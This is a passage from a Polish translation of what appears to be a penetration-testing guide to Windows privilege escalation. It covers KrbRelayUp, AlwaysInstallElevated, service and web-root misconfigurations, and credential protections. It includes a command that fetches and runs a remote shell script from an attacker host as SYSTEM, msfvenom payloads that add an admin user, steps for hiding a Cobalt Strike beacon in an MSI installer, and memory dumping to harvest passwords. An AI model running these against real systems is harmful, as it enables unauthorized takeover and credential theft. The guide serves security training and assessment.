- **Wykorzystanie**: umieść PoC, taki jak `VeeamHax.exe`, wraz z wymaganymi bibliotekami DLL Veeam w tym samym katalogu, a następnie uruchom ładunek SYSTEM przez lokalne gniazdo:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Usługa wykonuje polecenie jako SYSTEM.

Wskazany PoC demonstruje wykonanie polecenia jako SYSTEM, jeśli spełnione są jego dodatkowe wymagania wstępne; porada producenta opisuje problem ujawnienia poświadczeń.

## KrbRelayUp

Oryginalny opis domyślnego środowiska brzmiał:

W środowiskach Windows **z domeną** istnieje luka umożliwiająca **lokalne podniesienie uprawnień** w określonych warunkach. Warunki te obejmują środowiska, w których **podpisywanie LDAP nie jest wymuszane,** użytkownicy mają własne uprawnienia pozwalające im konfigurować **delegowanie z ograniczeniem opartym na zasobach (RBCD),** a użytkownicy mogą tworzyć komputery w domenie. Należy zauważyć, że te **wymagania** są spełnione przy użyciu **ustawień domyślnych**.

Lokalny przekaźnik Kerberos może umożliwić przejście od logowania użytkownika o niższych uprawnieniach do uprzywilejowanego zapisu w katalogu, jeśli odpowiedni serwer COM uwierzytelni się, a przekazywany podmiot ma uprawnienia do obiektu docelowego. [Dokumentacja KrbRelay](https://github.com/cube0x0/KrbRelay) opisuje zarówno zapisy LDAP RBCD, jak i zapisy `msDS-KeyCredentialLink` (poświadczenia typu shadow); KrbRelayUp automatyzuje niektóre z tych ścieżek. Łańcuch RBCD wymaga odpowiednich uprawnień delegowania i uprawnień do obiektu docelowego, natomiast łańcuch wykorzystujący poświadczenia typu shadow wymaga uprawnień do zapisu klucza poświadczeń oraz kontrolera KDC obsługującego uwierzytelnianie certyfikatem. Żadna z tych ścieżek nie wynika z samego członkostwa w domenie.

Sprawdź zasady [podpisywania LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) oraz [powiązania kanału LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) na właściwym kontrolerze domeny, listę ACL obiektu dla przekazywanej tożsamości oraz poziomy uwierzytelniania i personifikacji wybranej klasy COM. Znaczenie ma typ logowania wywołującego i kontekst poświadczeń: sesja WinRM może zachowywać się inaczej niż logowanie interaktywne lub z użyciem nowych poświadczeń. Routing zapory/OXID i zainstalowane aktualizacje również mogą wpłynąć na wynik. Permisywną zasadę lub pasującą listę ACL potraktuj jako kandydatów do przeglądu; pasywne rozpoznanie nie powinno wywoływać wymuszania COM, uwierzytelniania typu relay ani zapisów w katalogu. Poświadczenie cieniujące konta komputera może prowadzić do uzyskania biletu komputera, a osobna ścieżka DCSync jest możliwa tylko wtedy, gdy to konto ma wymagane uprawnienia do replikacji katalogu.

Znajdź **exploit w** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Więcej informacji o przebiegu ataku znajdziesz w [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Jeśli** te 2 wpisy w rejestrze są **włączone** (wartość wynosi **0x1**), użytkownicy z dowolnymi uprawnieniami mogą **instalować** (uruchamiać) pliki `*.msi` jako NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Ładunki Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Jeśli masz sesję Meterpretera, możesz zautomatyzować tę technikę za pomocą modułu **`exploit/windows/local/always_install_elevated`**

### PowerUP

Użyj polecenia `Write-UserAddMSI` z PowerUp, aby utworzyć w bieżącym katalogu binarny instalator MSI systemu Windows służący do eskalacji uprawnień. Ten skrypt zapisuje wstępnie skompilowany instalator MSI, który wyświetla monit o dodanie użytkownika/grupy (wymagany jest więc dostęp przez interfejs graficzny):

```
Write-UserAddMSI
```

Uruchom utworzony plik binarny, aby eskalować uprawnienia.

### <span class="translation-source-anchor" id="msi-wrapper"></span>Opakowanie MSI

Przeczytaj ten samouczek, aby dowiedzieć się, jak utworzyć wrapper MSI za pomocą tego narzędzia. Pamiętaj, że możesz opakować plik „**.bat**”, jeśli **po prostu** chcesz **uruchomić** **wiersze poleceń**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Tworzenie MSI za pomocą WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Tworzenie MSI za pomocą Visual Studio

- **Wygeneruj** w Cobalt Strike lub Metasploit **nowy ładunek TCP w pliku EXE systemu Windows** w lokalizacji `C:\privesc\beacon.exe`
- Otwórz **Visual Studio**, wybierz **Utwórz nowy projekt** i wpisz „installer” w polu wyszukiwania. Wybierz projekt **Setup Wizard** i kliknij **Dalej**.
- Nadaj projektowi nazwę, np. **AlwaysPrivesc**, jako lokalizację wybierz **`C:\privesc`** , zaznacz **umieść rozwiązanie i projekt w tym samym katalogu**, a następnie kliknij **Utwórz**.
- Klikaj **Dalej** , aż przejdziesz do kroku 3 z 4 (wybór plików do uwzględnienia). Kliknij **Dodaj** i wybierz właśnie wygenerowany ładunek Beacon. Następnie kliknij **Zakończ**.
- Zaznacz projekt **AlwaysPrivesc** w **Eksploratorze rozwiązań** , a następnie w oknie **Właściwości** zmień **TargetPlatform** z **x86** na **x64**.
  - Istnieją inne właściwości, które można zmienić, takie jak **Autor** i **Producent** , dzięki czemu zainstalowana aplikacja może wyglądać bardziej wiarygodnie.
- Kliknij projekt prawym przyciskiem myszy i wybierz **Widok > Akcje niestandardowe**.
- Kliknij **Instaluj** prawym przyciskiem myszy i wybierz **Dodaj akcję niestandardową**.
- Kliknij dwukrotnie **Folder aplikacji**, wybierz plik **beacon.exe** i kliknij **OK**. Dzięki temu ładunek beacon zostanie uruchomiony zaraz po uruchomieniu instalatora.
- W sekcji **Właściwości akcji niestandardowej** zmień **Run64Bit** na **True**.
- Na koniec **skompiluj** projekt.
  - Jeśli pojawi się ostrzeżenie `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, upewnij się, że platforma jest ustawiona na x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Instalacja MSI

Aby wykonać **instalację** złośliwego pliku `.msi` w **tle:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Aby wykorzystać tę lukę, możesz użyć: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antywirusy i narzędzia wykrywające

### <span class="translation-source-anchor" id="audit-settings"></span>Ustawienia inspekcji

Te ustawienia określają, co jest **rejestrowane**, dlatego warto zwrócić na nie uwagę.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Warto wiedzieć, gdzie wysyłane są dzienniki zdarzeń systemu Windows za pomocą funkcji Windows Event Forwarding.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

Funkcja **LAPS** służy do **zarządzania hasłami lokalnych administratorów** i zapewnia, że na komputerach dołączonych do domeny każde hasło jest **unikatowe, losowe i regularnie zmieniane** . Hasła te są bezpiecznie przechowywane w usłudze Active Directory i mogą uzyskać do nich dostęp wyłącznie użytkownicy, którym przyznano odpowiednie uprawnienia za pomocą list ACL. Dzięki temu uprawnieni użytkownicy mogą wyświetlać hasła lokalnych administratorów.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Jeśli ta funkcja jest aktywna, **hasła są przechowywane w postaci zwykłego tekstu w LSASS** (usługa podsystemu lokalnego urzędu zabezpieczeń).\
[**Więcej informacji o WDigest na tej stronie**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Ochrona LSA

Począwszy od **Windows 8.1**, firma Microsoft wprowadziła ulepszoną ochronę lokalnego urzędu zabezpieczeń (LSA), aby **blokować** próby **odczytu jego pamięci** lub wstrzykiwania kodu przez niezaufane procesy, zwiększając tym samym bezpieczeństwo systemu.\
[**Więcej informacji o ochronie LSA tutaj**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Credential Guard

**Credential Guard** wprowadzono w **Windows 10**. Jego zadaniem jest ochrona poświadczeń przechowywanych na urządzeniu przed zagrożeniami, takimi jak ataki typu pass-the-hash. [**Więcej informacji o Credential Guard znajdziesz tutaj.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Poświadczenia buforowane

**Poświadczenia domenowe** są uwierzytelniane przez **lokalny urząd zabezpieczeń** (LSA) i wykorzystywane przez składniki systemu operacyjnego. Gdy dane logowania użytkownika zostaną uwierzytelnione przez zarejestrowany pakiet zabezpieczeń, zwykle tworzone są poświadczenia domenowe tego użytkownika.\
[**Więcej informacji o poświadczeniach buforowanych znajdziesz tutaj**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Użytkownicy i grupy

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Wyliczanie użytkowników i grup

Sprawdź, czy któraś z grup, do których należysz, ma interesujące uprawnienia

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Grupy uprzywilejowane

Jeśli **należysz do grupy uprzywilejowanej, być może możesz podnieść swoje uprawnienia**. Dowiedz się tutaj więcej o grupach uprzywilejowanych i o tym, jak wykorzystać je do podniesienia uprawnień:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Manipulowanie tokenami

**Dowiedz się więcej** o tym, czym jest **token** , na tej stronie: [**Tokeny systemu Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Na tej stronie **dowiesz się więcej o interesujących tokenach** i o tym, jak je wykorzystać:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Zalogowani użytkownicy / sesje

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Foldery domowe

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Zasady haseł

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Pobieranie zawartości schowka

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Uruchomione procesy

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Uprawnienia do plików i folderów

Przede wszystkim, wyświetlając listę procesów, **sprawdź, czy w wierszu polecenia procesu nie ma haseł**.\
Sprawdź, czy możesz **nadpisać jakiś uruchomiony plik binarny** albo czy masz uprawnienia do zapisu w jego folderze, aby wykorzystać potencjalne [**ataki typu DLL hijacking**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Zawsze sprawdzaj, czy nie działają [**debuggery Electron/CEF/Chromium** ; możesz je wykorzystać do podniesienia uprawnień](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Nasłuchujący debugger może działać tylko przez krótki czas, dlatego jego brak w pojedynczym pasywnym odczycie portów nie dowodzi, że nigdy nie był dostępny. Powiąż każdy zaobserwowany nasłuchujący port z jego PID-em, właścicielem procesu oraz możliwością dostępu do niego przez użytkownika o niższych uprawnieniach; sama nazwa aplikacji lub flaga debugowania nie dowodzi możliwości wykonywania kodu między kontami użytkowników. Rutynowe wyliczanie informacji powinno odbywać się pasywnie, bez wysyłania poleceń debugera.

**Sprawdzanie uprawnień do plików binarnych procesów**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Sprawdzanie uprawnień do folderów zawierających pliki binarne procesów (**[**przejęcie biblioteki DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Katalogi dynamicznych preprocesorów Snort

Snort 2 może ładować biblioteki współdzielone z katalogu `dynamicpreprocessor directory` zadeklarowanego w konfiguracji wybranej za pomocą `snort.exe -c <config>`. W przypadku zaplanowanego zadania lub usługi uruchamiającej Snort na innym koncie sprawdź dokładnie tę konfigurację oraz ACL zadeklarowanego katalogu modułów. Jeśli Twój token umożliwia tworzenie tam plików, ta ścieżka jest kandydatem do przeglądu pod kątem wykonania kodu przy następnym ładowaniu modułów przez to zadanie lub usługę. Sprawdź efektywne uprawnienia konta, na którym uruchamiana jest usługa, aktywną konfigurację, zgodność modułów oraz wszelkie ograniczenia odmowy dostępu lub udziału; sama możliwość zapisu do katalogu nie dowodzi eskalacji. [Dokumentacja dynamicznych preprocesorów Snort](https://www.snort.org/documents/dpx-readme) opisuje ładowanie modułów w czasie działania.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Uprzywilejowana usługa WWW z katalogiem dokumentów, do którego można zapisywać

W instalacji Apache dla systemu Windows porównaj ścieżkę pliku wykonywalnego usługi i konto, na którym jest uruchamiana, z wartością `DocumentRoot` w aktywnym pliku `httpd.conf`. W typowym układzie XAMPP sprawdź plik `C:\xampp\apache\conf\httpd.conf` oraz ACL skonfigurowanego katalogu dokumentów, którym często jest `C:\xampp\htdocs`. Jeśli użytkownik o niższych uprawnieniach może tworzyć pliki w tym katalogu, a Apache działa jako `LocalSystem`, wykonanie kodu po stronie serwera może przekroczyć granicę uprawnień hosta. Potwierdź, że usługa działa, obsługiwana jest dokładnie ta ścieżka, a moduł obsługi po stronie serwera przetwarza dany typ pliku; sam zapis do katalogu dowodzi jedynie możliwości tworzenia plików. Sprawdź ACL bez zapisywania pliku testowego:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

W typowej instalacji WAMP usługa może wskazywać na plik `C:\wamp64\bin\apache\apache*\bin\httpd.exe` w katalogu wersji (lub `C:\wamp\...` w układzie 32-bitowym), z konfiguracją obok, w `conf\httpd.conf`, oraz domyślnym katalogiem głównym `C:\wamp64\www` lub `C:\wamp\www`. Sprawdź łącznie dokładny plik wykonywalny usługi, tożsamość, na której jest uruchamiana, efektywną wartość `DocumentRoot` (w tym rozwinięcie zmiennej `${INSTALL_DIR}` i nadpisania wirtualnych hostów) oraz ACL katalogu głównego. Możliwość zapisu do katalogu WAMP nie dowodzi, że Apache działa jako `SYSTEM` ani że wykonuje przesłany plik. [Apache opisuje sposób, w jaki usługa systemu Windows wybiera konfigurację](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Zapisywalny katalog główny IIS i tożsamość sieciowa puli aplikacji

W przypadku IIS powiąż katalog fizyczny, do którego można zapisywać, z **aktywną witryną/aplikacją** w pliku `applicationHost.config`, a następnie ustal skonfigurowaną pulę i moduł obsługi po stronie serwera. Kod umieszczony w obsługiwanym katalogu jest wykonywany z uprawnieniami puli tylko wtedy, gdy IIS przetwarza dany typ pliku, a ścieżka jest osiągalna. Przed uznaniem zapisywalnego katalogu za możliwość wykonania kodu sprawdź efektywne uprawnienia bieżącego użytkownika do tworzenia plików, stan środowiska uruchomieniowego witryny, moduł obsługi oraz nadpisania ustawień dla danej ścieżki.

Dynamiczna kompilacja ASP.NET to odrębna ścieżka wymagająca sprawdzenia: wygenerowane pliki w katalogu kompilacji aplikacji. Domyślnie jest to katalog `Temporary ASP.NET Files` w odpowiedniej instalacji .NET Framework, ale ustawienie `<compilation tempDirectory>` w aplikacji może to zmienić. [Microsoft opisuje lokalizację i podkatalogi poszczególnych aplikacji](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) oraz [zaleca odizolowanie katalogów kompilacji, gdy pule aplikacji nie ufają sobie nawzajem](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Jeśli token o niższych uprawnieniach może modyfikować wygenerowany kod źródłowy w pamięci podręcznej **konkretnej** aplikacji, ustal, czy aplikacja ponownie go kompiluje z użyciem bardziej uprzywilejowanej [tożsamości procesu roboczego](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Sama lista ACL pliku lub katalogu nie dowodzi możliwości wykonania kodu: powiąż pamięć podręczną z aktywną aplikacją, efektywnym tokenem i listą ACL, ustawieniami kompilacji, tożsamością procesu oraz czasem ponownej kompilacji. Korzystaj wyłącznie z przeglądu metadanych w trybie tylko do odczytu; podczas enumeracji nie wywołuj kompilacji ani nie modyfikuj plików pamięci podręcznej.

Pula IIS skonfigurowana jako `ApplicationPoolIdentity` lub `NetworkService` zwykle uwierzytelnia się w zasobach domeny jako **konto komputera hosta**, mimo że jej token lokalny może mieć niskie uprawnienia. `LocalSystem` ma już wysokie uprawnienia lokalne i również używa konta komputera w sieci; `LocalService` zwykle przedstawia anonimowe poświadczenia sieciowe. Pula `SpecificUser` używa zamiast tego skonfigurowanego dla niej konta. [Firma Microsoft opisuje te typy tożsamości](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) oraz [tożsamość sieciową puli aplikacji](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Pominięte ustawienie tożsamości może dziedziczyć wartości domyślne puli, które różnią się w zależności od generacji IIS, dlatego ustal efektywną konfigurację zamiast zgadywać na podstawie nazwy puli. Jeśli wykonanie kodu dotrze do puli korzystającej z tożsamości sieciowej konta komputera, oceń uprawnienia katalogowe **tego konkretnego komputera** . [DCSync](../active-directory-methodology/dcsync.md) wymaga uprawnień do replikacji w kontekście nazewnictwa domeny; sam bilet konta komputera ani rola hosta nie dowodzą ich posiadania. Pasywna enumeracja powinna obejmować sprawdzenie konfiguracji i list ACL bez przesyłania pliku, nawiązywania uwierzytelnienia sieciowego ani żądania biletów.

W przypadku czytelnego handlera ASP.NET, który uruchamia proces pomocniczy, prześledź przepływ każdej wartości pochodzącej z żądania przez uwierzytelnianie, deszyfrowanie, walidację i konstruowanie polecenia. Handler, który konkatenacją dołącza zdekodowany token do `ProcessStartInfo("cmd", "/c ...")`, może pozwolić metaznakom powłoki na zmianę polecenia; [firma Microsoft opisuje znaki specjalne w `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Ustal, czy niezaufany użytkownik rzeczywiście może wpłynąć na zdekodowaną wartość i wywołać handler, a następnie określ efektywną tożsamość puli aplikacji lub tożsamość przyjętą przez impersonację oraz tożsamość procesu potomnego. Czytelny wiersz kodu źródłowego, nasłuchujący port loopback ani słabość formatu tokenu same w sobie nie dowodzą możliwości wykonania uprzywilejowanego polecenia. Sprawdź kod źródłowy i konfigurację puli bez wysyłania sfałszowanych żądań ani uruchamiania procesu pomocniczego podczas pasywnej enumeracji.

W przypadku usługi PHP w systemie Windows ścieżka kontrolowana przez żądanie, przekazana do [`include` lub `require`](https://www.php.net/manual/en/function.include.php), może spowodować interpretację pliku PHP, który może modyfikować użytkownik o niższych uprawnieniach, z użyciem tożsamości procesu roboczego. Potwierdź, że żądanie może dotrzeć do tej instrukcji, rozstrzygnięta ścieżka wskazuje plik, który użytkownik o niższych uprawnieniach może modyfikować, a proces roboczy odczytywać, obowiązujące ograniczenia ścieżek PHP zezwalają na dołączenie pliku oraz proces roboczy rzeczywiście działa z wyższymi uprawnieniami. Nasłuchujący port loopback ani plik z prawem zapisu same w sobie nie potwierdzają tego łańcucha; podczas pasywnej enumeracji sprawdź kod źródłowy, tożsamość usługi i listy ACL plików bez wywoływania punktu końcowego.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Wyszukiwanie haseł w pamięci

Za pomocą **procdump** z pakietu Sysinternals możesz utworzyć zrzut pamięci działającego procesu. Usługi takie jak FTP przechowują **poświadczenia w pamięci w postaci jawnego tekstu**; spróbuj zrzucić pamięć i odczytać poświadczenia.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Niebezpieczne aplikacje GUI

**Aplikacje działające jako SYSTEM mogą umożliwiać użytkownikowi uruchomienie CMD lub przeglądanie katalogów.**

Przykład: „Pomoc i obsługa techniczna systemu Windows” (Windows + F1), wyszukaj „wiersz polecenia”, kliknij „Kliknij, aby otworzyć wiersz polecenia”

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Import plików projektów z podwyższonymi uprawnieniami

Aplikacja, która automatycznie otwiera projekty z katalogu podrzędnego, w którym użytkownik o niższych uprawnieniach może zapisywać, przekracza granicę zaufania danych wejściowych w kontekście konta importera. Sprawdź **dokładną ścieżkę z prawem zapisu**, proces lub zadanie, które ją otwiera, jego efektywną tożsamość oraz wersję kompilacji parsera. [Historyczny problem z otwieraniem/przywracaniem projektu Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) umożliwiał używanie zewnętrznych jednostek XML w metadanych projektu; jednostka sieciowa w systemie Windows mogła spowodować uwierzytelnienie z konta importującego, jeśli pozwalają na to [zasady dotyczące wychodzącego ruchu SMB i NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking). To przesłanka wskazująca na możliwość ujawnienia danych uwierzytelniających, a nie natychmiastowego uzyskania uprawnień administratora: odpowiedź musi dać się wykorzystać za pośrednictwem odrębnej, autoryzowanej lub podatnej ścieżki, a bieżące kompilacje należy ocenić pod kątem faktycznego stanu poprawek. Nie otwieraj spreparowanego projektu podczas pasywnej enumeracji; sprawdź przebieg importu i listy ACL.

## <span class="translation-source-anchor" id="services"></span>Usługi

Prawo obiektu Menedżera sterowania usługami (SCM) [`SC_MANAGER_CREATE_SERVICE` do tworzenia usług](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) jest odrębne od praw dotyczących istniejącej usługi. Pomyślne żądanie dostępu tylko do odczytu do [`OpenSCManager` dotyczące tego uprawnienia](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) jest wskazówką do dalszej analizy, a nie dowodem, że można uruchomić nową usługę. [`CreateService` zwraca uchwyt](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) z prawami dostępu do usługi zażądanymi podczas jej tworzenia; późniejsze ponowne otwarcie usługi wiąże się z odrębnym sprawdzeniem dostępu i może się nie powieść, nawet jeśli można było użyć pierwotnego uchwytu. Osobno zweryfikuj efektywny token lokalny lub zdalny, przyznane prawa uchwytu, konto usługi, zasady jej uruchamiania oraz ścieżkę pliku wykonywalnego. Nie twórz ani nie uruchamiaj usługi podczas pasywnej enumeracji.

W przypadku zdalnej ścieżki instalacji usługi powiąż te prawa SCM z udziałem na komputerze docelowym, do którego **to samo logowanie sieciowe** ma prawo zapisu, bazowymi listami ACL NTFS oraz lokalną ścieżką pliku wykonywalnego, który konto usługi może uruchomić. Konto bez uprawnień administratora może przekroczyć tę granicę, jeśli występują zarówno wyjątkowo szerokie prawa SCM, jak i ścieżka umieszczania plików; udział administracyjny nie jest warunkiem koniecznym. Sam dostęp do udziału z prawem zapisu albo sama przesłanka wskazująca na możliwość utworzenia usługi przez SCM nie dowodzą, że nową usługę można uruchomić z wyższą tożsamością.

Istniejąca usługa może wywołać pomocniczy plik wykonywalny podczas uruchamiania, zamykania lub innego zdarzenia cyklu życia, nawet jeśli tego pliku nie ma w jej `ImagePath`. Jeśli nazwa pomocnika jest rozwiązywana do katalogu, w którym użytkownik o niższych uprawnieniach może zapisywać, a usługa działa z wyższą tożsamością, brakujący plik pomocniczy może być kandydatem do warunkowej podmiany. Potwierdź **faktyczny kod usługi lub udokumentowane wywołanie pomocnika**, rozwiązaną ścieżkę pliku wykonywalnego i kolejność wyszukiwania, prawa do tworzenia katalogu, tożsamość usługi oraz dostępny wyzwalacz cyklu życia. Sam katalog usługi z prawem zapisu albo sam brakujący plik nie dowodzą, że usługa go załaduje; podczas pasywnej analizy nie należy uruchamiać ani zatrzymywać usługi.

W przypadku istniejącej usługi [`SERVICE_START` pozwala przekazywać argumenty do `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); różni się ono od [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Przed uznaniem prawa do uruchamiania usługi za coś więcej niż prawo do jej kontrolowania zapoznaj się z jej kodem lub udokumentowanym interfejsem. Jeśli używa argumentu wybranego przez wywołującego jako ścieżki logu lub eksportu, sprawdź tożsamość usługi, dokładny przepływ argumentu do operacji zapisu, ograniczenia ścieżek oraz uprawnienia do **utworzonego pliku**. Zapis w chronionym katalogu może prowadzić do eskalacji uprawnień tylko wtedy, gdy istnieje osobny uprzywilejowany proces lub moduł ładujący, który akceptuje ten plik; sam zapis do logu lub prawo do uruchamiania usługi nie wystarczą. Pasywna inwentaryzacja nie powinna uruchamiać usługi ani tworzyć pliku testowego.

W przypadku agenta monitorującego NSClient++ dostępny do odczytu plik `nsclient.ini` jest **wskazówką do przeglądu konfiguracji**: mogą się w nim znajdować dane logowania do interfejsu WWW, a plik `boot.ini` może przekierowywać konfigurację do innej lokalizacji. Sprawdź rzeczywiste konto usługi, nasłuchujący interfejs WEB i zasady dostępu, a także to, czy uwierzytelniona rola może zmieniać ustawienia lub skrypty. Wykonywanie z podwyższonymi uprawnieniami wymaga ponadto `CheckExternalScripts` (lub innej włączonej ścieżki wykonywania), skutecznego uprawnienia do rejestrowania lub modyfikowania polecenia oraz wyzwalacza, który uruchomi je w kontekście tożsamości usługi. Nasłuchujący wyłącznie na interfejsie loopback listener może nadal być dostępny dla lokalnego użytkownika, ale sama ścieżka pliku, hasło ani listener nie potwierdzają istnienia tych uprawnień. Podczas pasywnego rozpoznania sprawdź metadane i uprawnienia, nie wyświetlając sekretów ani nie wywołując interfejsu API WWW. Zobacz [układ plików NSClient++](https://nsclient.org/docs/concepts/file-layout/), [wskazówki dotyczące bezpieczeństwa interfejsu WWW i skryptów](https://nsclient.org/docs/setup/securing/) oraz [konfigurację skryptów zewnętrznych](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

W przypadku usługi, której `ImagePath` wskazuje na `nssm.exe`, sprawdź rzeczywiste konto uruchomieniowe usługi oraz wartość `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM zapisuje tam aplikację potomną](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), natomiast `AppDirectory` to skonfigurowany katalog roboczy. Zanim uznasz uprawnienia wrappera za wyznaczające całą granicę bezpieczeństwa usługi, sprawdź plik wykonywalny procesu potomnego i listy ACL jego katalogu nadrzędnego. Lokalny punkt końcowy WCF lub SOAP udostępniany przez ten proces potomny stanowi odrębną wskazówkę do analizy: potwierdź, że użytkownik o niższych uprawnieniach może połączyć się z listenerem, dokładna operacja przyjmuje jego dane wejściowe oraz proces potomny usługi wykonuje niebezpieczną operację z wyższymi uprawnieniami. Samo konto usługi, adres URL punktu końcowego ani ścieżka z prawem zapisu nie dowodzą możliwości eskalacji uprawnień; podczas pasywnego rozpoznania nie wywołuj operacji usługi.

